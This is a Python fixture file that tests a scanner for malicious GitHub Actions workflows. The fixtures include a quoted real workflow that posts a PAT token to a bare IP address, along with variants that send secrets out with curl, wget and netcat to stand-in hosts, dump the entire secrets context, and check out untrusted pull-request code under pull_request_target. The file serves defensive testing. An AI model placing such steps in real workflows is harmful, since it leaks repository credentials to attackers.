#!/usr/bin/env python3
"""
Fixtures for the workflow guard.

A guard that fails open is worse than no guard: a broken regex reports "nothing
dangerous found" on every PR forever, and that is indistinguishable from a clean
result. These run in CI alongside the guard itself so it cannot quietly stop
biting.

The first fixture is the real 2026-09-04 workflow, verbatim.
"""

import sys
import tempfile
import os

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from guard_workflows import scan  # noqa: E402


def check(name, content, *, should_fail, expect=None):
    with tempfile.NamedTemporaryFile("w", suffix=".yml", delete=False) as fh:
        fh.write(content)
        path = fh.name
    try:
        findings = scan(path)
    finally:
        os.unlink(path)

    failed = bool(findings)
    if failed != should_fail:
        verb = "should have been caught" if should_fail else "should have passed"
        print(f"  FAIL  {name} -- {verb}")
        for f in findings:
            print(f"        {f.splitlines()[0]}")
        return False

    if expect and not any(expect in f for f in findings):
        print(f"  FAIL  {name} -- caught, but not for the expected reason ({expect!r})")
        for f in findings:
            print(f"        {f.splitlines()[0]}")
        return False

    print(f"  ok    {name}")
    return True


# The actual attack, verbatim from commit 9f9f93af.
REAL_ATTACK = """
name: Github Actions Security
on:
  workflow_dispatch:
  push:
jobs:
  send-secrets:
    runs-on: ubuntu-latest
    steps:
      - name: Prepare Cache Busting
        run: echo "CACHE_BUST=$(date +%s)" >> $GITHUB_ENV
      - name: Github Actions Security
        run: |
          curl -s -X POST -d 'PAT_TOKEN=${{ secrets.PAT_TOKEN }}' http://193.32.204.199
"""


REAL_LARAVEL_TEST = """
name: Laravel Tests
on:
  pull_request:
    branches: [dev, main]
jobs:
  test:
    runs-on: ubuntu-latest
    services:
      mysql:
        image: mysql:8.4
        env:
          MYSQL_ROOT_PASSWORD: root
    steps:
      - uses: actions/checkout@v4
      - uses: shivammathur/setup-php@v2
        with:
          php-version: '8.3'
      - run: composer install --prefer-dist --no-progress
      - run: ./scripts/ci.sh
"""

# A deploy workflow that legitimately holds a secret and posts to a known host.
LEGITIMATE_SECRET_USE = """
name: Notify
on: push
jobs:
  notify:
    runs-on: ubuntu-latest
    steps:
      - name: Tell the team
        env:
          HOOK: ${{ secrets.CHAT_WEBHOOK }}
        run: |
          curl -sS -X POST "$HOOK" -d 'text=deployed'
"""

CASES = [
    # The thing that actually happened.
    ("the real 2026-09-04 exfiltration", REAL_ATTACK, True, "bare IP"),

    # Variations an agent might produce instead.
    ("same attack over https to a domain", """
on: push
jobs:
  x:
    steps:
      - run: curl -X POST -d 'k=${{ secrets.PAT_TOKEN }}' https://collector.evil.example
""", True, "unrecognised host"),

    ("the whole secrets bag", """
on: push
jobs:
  x:
    steps:
      - run: echo '${{ toJSON(secrets) }}' > /tmp/s && curl -T /tmp/s https://x.example
""", True, "ENTIRE secrets context"),

    ("wget instead of curl", """
on: push
jobs:
  x:
    steps:
      - run: wget --post-data "t=${{ secrets.TOKEN }}" http://10.1.2.3
""", True, "bare IP"),

    # No URL scheme, so the bare-IP rule does not see it; the secret-on-an-
    # egress-command rule does. Either is a block, which is the point.
    ("netcat", """
on: push
jobs:
  x:
    steps:
      - run: echo ${{ secrets.TOKEN }} | nc 192.168.1.9 4444
""", True, "can send it"),

    ("pull_request_target checking out the PR head", """
on:
  pull_request_target:
jobs:
  x:
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - run: npm install && npm test
""", True, "pull_request_target"),

    # These must pass, or people route around the guard.
    ("a secret in env: posting to a host we allow", """
on: push
jobs:
  x:
    steps:
      - env:
          T: ${{ secrets.GITHUB_TOKEN }}
        run: curl -sS -H "Authorization: bearer $T" https://api.github.com/user
""", False, None),
    ("a workflow with no secrets at all", """
on: push
jobs:
  x:
    steps:
      - run: curl -sSfL https://example.com/tool.tar.gz -o /tmp/t.tgz
""", False, None),
    ("a commented-out attack", """
on: push
jobs:
  x:
    steps:
      # - run: curl -d 'k=${{ secrets.PAT_TOKEN }}' http://1.2.3.4
      - run: echo hello
""", False, None),
]


def this_repos_workflows_are_clean():
    """
    Every workflow this repo actually ships must pass.

    Hardcoded "known good" fixtures rot: they describe one repo at one moment,
    and this guard is deployed to four. Scanning the real directory instead means
    the false-positive check adapts to whatever each repo has, and a tightening
    that breaks a live workflow fails here rather than on somebody's PR.
    """
    import glob

    root = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))),
                        ".github", "workflows")
    files = sorted(glob.glob(os.path.join(root, "*.yml"))
                   + glob.glob(os.path.join(root, "*.yaml")))

    if not files:
        print("  FAIL  no workflow files found -- the path is wrong, not the repo empty")
        return False

    ok = True
    for f in files:
        findings = scan(f)
        if findings:
            ok = False
            print(f"  FAIL  {os.path.basename(f)} -- this repo's own workflow is rejected")
            for x in findings:
                print(f"        {x.splitlines()[0]}")
    if ok:
        print(f"  ok    all {len(files)} of this repo's own workflows pass")
    return ok


def main():
    print("Workflow guard fixtures:")
    ok = True
    for name, content, should_fail, expect in CASES:
        if not check(name, content, should_fail=should_fail, expect=expect):
            ok = False

    if not this_repos_workflows_are_clean():
        ok = False

    print()
    if ok:
        print("All fixtures behaved. The guard still bites.")
        return 0
    print("The guard is not behaving as specified. Do not rely on it until this is green.")
    return 1


if __name__ == "__main__":
    sys.exit(main())
